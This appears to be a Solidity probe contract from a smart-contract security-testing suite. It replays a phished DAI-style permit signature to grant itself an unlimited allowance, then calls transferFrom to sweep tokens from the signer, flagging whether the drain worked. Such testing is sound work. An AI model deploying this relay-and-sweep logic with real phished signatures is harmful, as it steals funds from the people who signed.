// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IProbe} from "../core/IProbe.sol";

/// @dev the DAI-style permit + ERC-20 transferFrom surface this probe touches.
interface IDaiPermitLike {
    function permit(
        address holder,
        address spender,
        uint256 nonce,
        uint256 expiry,
        bool allowed,
        uint8 v,
        bytes32 r,
        bytes32 s
    ) external;
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
}

/// @title DaiPermitRelayProbe - relay a phished DAI-style `permit` (allowed-bool) and sweep
/// @notice A2 (signature class), DAI `permit` variant. Unlike ERC-2612 the signed message carries
///         no `value`; `allowed=true` grants an UNLIMITED allowance to the named `spender`. A victim
///         phished into signing such a permit for the drainer address lets the drainer pull any
///         amount. Parameterized only by the captured artifact (token, amount to pull, nonce,
///         expiry, v, r, s); `allowed` is implicitly true (that is what a drain permit sets). Never
///         reverts on a blocked attempt -> a correct DAI permit that rejects the signature is SAFE.
contract DaiPermitRelayProbe is IProbe {
    address public immutable token;
    uint256 public immutable amount;
    uint256 public immutable nonce;
    uint256 public immutable expiry;
    uint8 internal immutable sigV;
    bytes32 internal immutable sigR;
    bytes32 internal immutable sigS;

    constructor(address token_, uint256 amount_, uint256 nonce_, uint256 expiry_, uint8 v_, bytes32 r_, bytes32 s_) {
        token = token_;
        amount = amount_;
        nonce = nonce_;
        expiry = expiry_;
        sigV = v_;
        sigR = r_;
        sigS = s_;
    }

    function id() external pure returns (string memory) {
        return "permit.dai-relay";
    }

    function attempt(address subject) external returns (bool drained) {
        try IDaiPermitLike(token).permit(subject, address(this), nonce, expiry, true, sigV, sigR, sigS) {} catch {}
        try IDaiPermitLike(token).transferFrom(subject, address(this), amount) returns (bool ok) {
            drained = ok;
        } catch {
            drained = false;
        }
    }
}
